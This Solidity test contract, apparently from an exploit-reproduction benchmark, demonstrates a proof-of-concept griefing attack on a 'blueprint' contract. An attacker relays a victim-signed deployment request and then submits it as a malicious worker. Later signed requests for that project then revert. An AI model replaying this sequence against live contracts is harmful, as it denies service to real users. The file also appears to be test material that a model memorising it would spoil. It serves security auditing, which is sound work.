// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_509_L02_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    string private constant SERVER_URL = "app.crestal.network";
    bytes4 private constant SIG_SELECTOR =
        bytes4(keccak256("createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)"));

    address private victim;
    address private attacker;

    function _sign(bytes32 projectId, string memory proposal) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _probeSigned(bytes32 projectId, string memory proposal) internal returns (bool) {
        bytes memory sig = _sign(projectId, proposal);
        bytes memory data = abi.encodeWithSelector(SIG_SELECTOR, projectId, proposal, SERVER_URL, sig);
        vm.prank(attacker);
        return _probe("signedDeploymentRequest", address(blueprint), data);
    }

    function _submitSigned(bytes32 projectId, string memory proposal) internal returns (bytes32) {
        bytes memory sig = _sign(projectId, proposal);
        vm.prank(attacker);
        return blueprint.createProjectIDAndDeploymentRequestWithSig(projectId, proposal, SERVER_URL, sig);
    }

    function exploit() internal override {
        victim = vm.addr(PK);
        attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Before probe: a legitimate signed deployment request for a fresh project succeeds.
        bytes32 projectA = keccak256("projectA");
        bool okBefore = _probeSigned(projectA, "proposalA");
        assertTrue(okBefore, "before probe failed");

        // Attack: relayer submits owner-signed request for project B, then malicious worker picks it up.
        bytes32 projectB = keccak256("projectB");
        bytes32 requestID = _submitSigned(projectB, "proposalB");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectB, requestID);

        // After probe: a fresh signed deployment request for the same project must now be blocked.
        bool okAfter = _probeSigned(projectB, "proposalB2");
        assertFalse(okAfter, "after probe succeeded");

        // The claimed root cause is that requestDeploymentID is non-zero.
        // If the vulnerability exists, the fresh request must revert with that specific reason.
        bytes memory sigB2 = _sign(projectB, "proposalB2");
        vm.prank(attacker);
        vm.expectRevert("deployment requestID already exists");
        blueprint.createProjectIDAndDeploymentRequestWithSig(projectB, "proposalB2", SERVER_URL, sigB2);
    }
}
